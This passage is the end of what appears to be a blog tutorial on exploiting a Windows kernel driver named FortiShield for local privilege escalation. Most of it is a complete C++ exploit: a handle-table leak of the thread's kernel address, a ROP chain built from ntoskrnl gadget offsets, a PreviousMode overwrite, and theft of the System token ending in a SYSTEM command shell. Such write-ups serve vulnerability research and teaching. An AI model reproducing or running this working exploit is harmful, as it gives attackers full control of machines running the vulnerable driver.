        tbl = (HANDLE_TABLE*)realloc(tbl, sz *= 2);

    PVOID kThread = NULL;
    for (ULONG i = 0; i < tbl->Count; i++)
        if ((HANDLE)(ULONG_PTR)tbl->Handles[i].Handle == hMe &&
            tbl->Handles[i].Type == THREAD_OBJECT_TYPE)
            kThread = tbl->Handles[i].Object;

    free(tbl); CloseHandle(hMe);
    return kThread;
}
```

Now, for our final step, stealing the System token and restoring the PreviousMode bit (I will not be explaining this since I did it in the previous 2-3 blogs, but it's pretty much self explanatory):

```cpp
	QWORD sysEPROC = getSystemEProcess(); 
    QWORD sysToken = kRead(sysEPROC + EPROCESS_TOKEN) & ~0xFULL;
    DWORD myPid    = GetCurrentProcessId();
    QWORD cur      = sysEPROC;

    while (TRUE) {
        cur = kRead(cur + EPROCESS_FLINK) - EPROCESS_FLINK;
        if ((DWORD)kRead(cur + EPROCESS_PID) == myPid) {
            kWrite(cur + EPROCESS_TOKEN, sysToken);
            printf("[+] Token stolen spawning SYSTEM shell\n");
            break;
        }
    if (cur == sysEPROC) { printf("[-] Process not found\n"); break; }
    }

    // Restore PreviousMode to UserMode
    kWrite((DWORD64)kThread + KTHREAD_PREVMODE,
           (kRead((DWORD64)kThread + KTHREAD_PREVMODE) & 0xFFFFFFFFFFFFFF00ULL) | 1);

	printf("[*] Trigger returned. Spawning shell...\n");
	system("cmd.exe");
```

Before I show you the final script, you need to remember that we are calling undocumented APIs, so you need to include these at the beginning of your script :

```cpp
#pragma comment(lib, "psapi")

typedef ULONGLONG QWORD;
typedef NTSTATUS(WINAPI* _NtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS(WINAPI* _NtWriteVirtualMemory)(HANDLE, PVOID, PVOID, ULONG, PULONG);
```
To get the kernel address of our thread object, we call NtQuerySystemInformation with SystemHandleInformation (0x10). This returns a buffer containing every open handle on the system with the following layout:
```
typedef struct { USHORT Pid; USHORT Trace; UCHAR Type; UCHAR Attr; USHORT Handle; PVOID Object; ULONG Access; } HANDLE_ENTRY;
typedef struct { ULONG Count; HANDLE_ENTRY Handles[1]; } HANDLE_TABLE;
```

And then the offsets as well :

```cpp
#define SYSTEM_HANDLE_INFO   0x10
#define THREAD_OBJECT_TYPE   0x08
#define EPROCESS_PID         0x2e0
#define EPROCESS_FLINK       0x2e8
#define EPROCESS_TOKEN       0x358
#define KTHREAD_PREVMODE     0x232
```

Finally, this is the final look of our very unorganized script :

```cpp
#include <iostream>
#include <stdio.h>
#include <stdlib.h>
#include <Windows.h>
#include <Psapi.h>
#pragma comment(lib, "psapi")

typedef ULONGLONG QWORD;                                          
typedef NTSTATUS(WINAPI* _NtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS(WINAPI* _NtWriteVirtualMemory)(HANDLE, PVOID, PVOID, ULONG, PULONG);

typedef struct {
    USHORT Pid; USHORT Trace; UCHAR Type; UCHAR Attr;
    USHORT Handle; PVOID Object; ULONG Access;
} HANDLE_ENTRY;

typedef struct {
    ULONG Count;
    HANDLE_ENTRY Handles[1];
} HANDLE_TABLE;

#define SYSTEM_HANDLE_INFO   0x10
#define THREAD_OBJECT_TYPE   0x08
#define EPROCESS_PID         0x2e0      
#define EPROCESS_FLINK       0x2e8      
#define EPROCESS_TOKEN       0x358     
#define KTHREAD_PREVMODE     0x232     
/*
DWORD WINAPI trigger_callback(LPVOID)
{
	if (!MoveFileExA("test.txt", "test2.txt", MOVEFILE_REPLACE_EXISTING)) // Triggers the MJ_SET_INFORMATION routine in the kernel (value of 6), which doesn't trigger the IOCTL until specific apis are called.
	// One of these APIs is our beloved MoveFileExA, It could also be at the end of the code, it won't matter.
	{
		printf("[!] MoveFileExA failed: %d\n", GetLastError());
	}
	return 0;
}
*/
PVOID GetkThread() {
    HANDLE hMe = OpenThread(THREAD_QUERY_INFORMATION, FALSE, GetCurrentThreadId());
    _NtQuerySystemInformation NtQSI = (_NtQuerySystemInformation)
        GetProcAddress(GetModuleHandleA("ntdll"), "NtQuerySystemInformation");

    ULONG sz = 1 << 20;
    HANDLE_TABLE* tbl = (HANDLE_TABLE*)malloc(sz);
    while (NtQSI(SYSTEM_HANDLE_INFO, tbl, sz, NULL) == (NTSTATUS)0xC0000004L)
        tbl = (HANDLE_TABLE*)realloc(tbl, sz *= 2);

    PVOID kThread = NULL;
    for (ULONG i = 0; i < tbl->Count; i++)
        if ((HANDLE)(ULONG_PTR)tbl->Handles[i].Handle == hMe &&
            tbl->Handles[i].Type == THREAD_OBJECT_TYPE)
            kThread = tbl->Handles[i].Object;

    free(tbl); CloseHandle(hMe);
    return kThread;
}

QWORD getSystemEProcess() { 
    _NtQuerySystemInformation NtQSI = (_NtQuerySystemInformation)
        GetProcAddress(GetModuleHandleA("ntdll"), "NtQuerySystemInformation");
    ULONG sz = 1 << 21;
    HANDLE_TABLE* tbl = (HANDLE_TABLE*)HeapAlloc(GetProcessHeap(), 0, sz);
    NtQSI(SYSTEM_HANDLE_INFO, tbl, sz, NULL);
    return (QWORD)tbl->Handles[0].Object;
}

// read function 
QWORD kRead(QWORD addr) {
    QWORD val = 0;
    ReadProcessMemory(GetCurrentProcess(), (PVOID)addr, &val, 8, NULL);
    return val;
}

//write function

void kWrite(QWORD addr, QWORD val) {
    _NtWriteVirtualMemory NtWVM = (_NtWriteVirtualMemory)
        GetProcAddress(GetModuleHandleA("ntdll"), "NtWriteVirtualMemory");
    NtWVM(GetCurrentProcess(), (PVOID)addr, &val, 8, NULL);
}

int main()
{
	HANDLE hDevice = CreateFileA("\\\\.\\FortiShield", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
	if (hDevice == INVALID_HANDLE_VALUE)
	{
		printf("[!] Error while creating a handle to the driver: %d\n", GetLastError());
		exit(1);
	}

	HANDLE hFile = CreateFileA("test.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
	if (hFile == INVALID_HANDLE_VALUE)
	{
		printf("[!] CreateFileA(test.txt) failed: %d\n", GetLastError());
		exit(1);
	}

	LPVOID drivers[1024];
	DWORD cb;
	BOOL hDev = EnumDeviceDrivers(drivers,sizeof(drivers),&cb);
	printf("[+] ntoskernel.exe : 0x%p\n", drivers[0]);
	LPVOID nt = drivers[0];
	LPVOID fs = drivers[69];
	printf("[+] FortiShield.sys : 0x%p\n", drivers[69]);
	WCHAR name[256];/*
	for(int i = 0; i < 1025;i++){
		if(GetDeviceDriverBaseNameW(drivers[i], name, 256)){
			if (_wcsicmp(name, L"FortiShield.sys") == 0){
				printf("[+] found at i = %d\n", i);
			}else{continue;}
		}
	}*/
	CloseHandle(hFile);       // must close — otherwise MoveFileEx hits ERROR_SHARING_VIOLATION
	DeleteFileA("test2.txt"); // stale destination from a prior run only
	BYTE var {0x90};
	PBYTE shellcode = (PBYTE)VirtualAlloc(0, 0x1000, MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
	memcpy(shellcode, "0x90", sizeof(shellcode));
	printf("[*] Shellcode buffer at: 0x%p \n", shellcode);

	//ROP: 

    PVOID  kThread  = GetkThread();

	PDWORD64 fakeStack = (PDWORD64)VirtualAlloc((LPVOID)0x82FF0000, 0x18000,
		MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
	if (!fakeStack) {
		printf("[-] VirtualAlloc for fake stack failed: %d\n", GetLastError());
		return 1;
	}
	memset(fakeStack, 0, 0x18000);
	fakeStack = (PDWORD64)0x83000000;

	DWORD idx = 0;
	//fakeStack[idx++] = (DWORD64)nt + 0xf64c0;        // KeRaiseIrqlToDpcLevel (or your first gadget)
	fakeStack[idx++] = (DWORD64)nt + 0x19080C;  // [0]  pop rax; ret
	fakeStack[idx++] = (DWORD64)nt + 0x19080C;  // [1]  value for rax (addr of pop rax; ret)
	fakeStack[idx++] = (DWORD64)nt + 0x1900E1;  // [2]  mov rcx, rsi; call rax  :  RCX = RSI
	fakeStack[idx++] = (DWORD64)nt + 0x511054;  // [3]  mov rax, rcx; ret       :  RAX = RSI
	fakeStack[idx++] = (DWORD64)nt + 0x0BAA1C;  // [4]  pop rcx; ret
	fakeStack[idx++] = 0x28;            // [5]  offset to subtract
	fakeStack[idx++] = (DWORD64)nt + 0x58720C;  // [6]  sub rax, rcx; ret       :  RAX = RSI - 0x28

	fakeStack[idx++] = (DWORD64)nt + 0x0BAA1C;  // [7]  pop rcx; ret
	fakeStack[idx++] = (DWORD64)fs + 0x2F73;    // [8]  new return address (past both calls)
	fakeStack[idx++] = (DWORD64)nt + 0x006C6B;  // [9]  mov [rax], rcx; ret    :  patch kernel stack
	fakeStack[idx++] = (DWORD64)nt + 0x0BAA1C;  // [10] pop rcx; ret
	fakeStack[idx++] = 0x830000B0;     // [11] &fakeStack[22] (= 0x83000000 + 22*8)
	fakeStack[idx++] = (DWORD64)nt + 0x23B94B;  // [12] mov [rcx], rax; ret   :  fakeStack[22] = kernel RSP
	fakeStack[idx++] = (DWORD64)nt + 0x19080C;  // [13] pop rax; ret
	fakeStack[idx++] = 0;               // [14] NULL value
	fakeStack[idx++] = (DWORD64)nt + 0x0BAA1C;  // [15] pop rcx; ret
	fakeStack[idx++] = (DWORD64)fs + 0x0D150;   // [16] &qword_1D150
	fakeStack[idx++] = (DWORD64)nt + 0x23B94B;  // [17] mov [rcx], rax; ret   :  qword_1D150 = 0

	fakeStack[idx++] = (DWORD64)nt + 0x19080C;  // [18] pop rax; ret
	fakeStack[idx++] = (DWORD64)kThread + KTHREAD_PREVMODE; // [19] &PreviousMode
	fakeStack[idx++] = (DWORD64)nt + 0x825ED;   // [20] mov byte [rax], 0; ret :  PreviousMode = 0
	fakeStack[idx++] = (DWORD64)nt + 0x3454A0;  // [21] pop rsp; ret

	PDWORD64 InputBuffer = PDWORD64(VirtualAlloc(0, 0x1000, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE));
	memset(InputBuffer, 0, 0x1000); 
	InputBuffer[0] = (DWORD64)nt+0x306696; // The address being called with the "&" | We will now attempt to create ROP and use previous mode to get a System shell (supposedly)

	DWORD IoControlCode = 0x220028;
	DWORD InputBufferLength = 0x8;
	ULONGLONG OutputBuffer = 0x0;
	DWORD OutputBufferLength = 0x0;
	DWORD lpBytesReturned;
	/*
	HANDLE hTrigger = CreateThread(NULL, 0, trigger_callback, NULL, CREATE_SUSPENDED, NULL); // necessary for neat execution (just keep running all the time as shown below at ResumeThread(hTrigger))
	if (hTrigger == NULL)
	{
		printf("[!] CreateThread failed: %d\n", GetLastError());
		exit(1);
	}
	if (!SetThreadPriority(hTrigger, THREAD_PRIORITY_HIGHEST))
	{
		printf("[!] SetThreadPriority failed: %d\n", GetLastError());
		exit(1);
	}
	*/
	
	BOOL triggerIOCTL = DeviceIoControl(hDevice, IoControlCode, (LPVOID)InputBuffer, InputBufferLength, (LPVOID)&OutputBuffer, OutputBufferLength, &lpBytesReturned, NULL);
	//ResumeThread(hTrigger);
	//WaitForSingleObject(hTrigger, INFINITE);
	//CloseHandle(hTrigger);
	for(int i = 0; i < 200; i++){
		MoveFileExA("test.txt", "test2.txt", MOVEFILE_REPLACE_EXISTING); // needs to be called after the IOCTL so that it executes everything after everything is setup, since it only runs when MoveFileExA is called.
	}
	InputBuffer[0] = 0;
	DeviceIoControl(hDevice, IoControlCode, (LPVOID)InputBuffer, InputBufferLength, (LPVOID)&OutputBuffer, OutputBufferLength, &lpBytesReturned, NULL);
	QWORD sysEPROC = getSystemEProcess(); 
    QWORD sysToken = kRead(sysEPROC + EPROCESS_TOKEN) & ~0xFULL;
    DWORD myPid    = GetCurrentProcessId();
    QWORD cur      = sysEPROC;

    while (TRUE) {
        cur = kRead(cur + EPROCESS_FLINK) - EPROCESS_FLINK;
        if ((DWORD)kRead(cur + EPROCESS_PID) == myPid) {
            kWrite(cur + EPROCESS_TOKEN, sysToken);
            printf("[+] Token stolen spawning SYSTEM shell\n");
            break;
        }
    if (cur == sysEPROC) { printf("[-] Process not found\n"); break; }
    }

    // Restore PreviousMode to UserMode
    kWrite((DWORD64)kThread + KTHREAD_PREVMODE,
           (kRead((DWORD64)kThread + KTHREAD_PREVMODE) & 0xFFFFFFFFFFFFFF00ULL) | 1);

	printf("[*] Trigger returned. Spawning shell...\n");
	system("cmd.exe");
}
```

Now, you may realize that I have commented out the CreateThread API, that also calls MoveFileExA. I found it better to just use a for loop, although it's not necessarily as good as making a thread run infinitly, which has better chances of success.

You can try for yourself, but most importantly, let's see the end result :

<img width="998" height="505" alt="image" src="https://github.com/user-attachments/assets/7c45e1c4-1773-46b4-8fdc-080fe189deaa" />

w00t!

I'll call it a day for this one, please let me know if you found any errors and I'll try to fix it ASAP. I'll see you next time! 
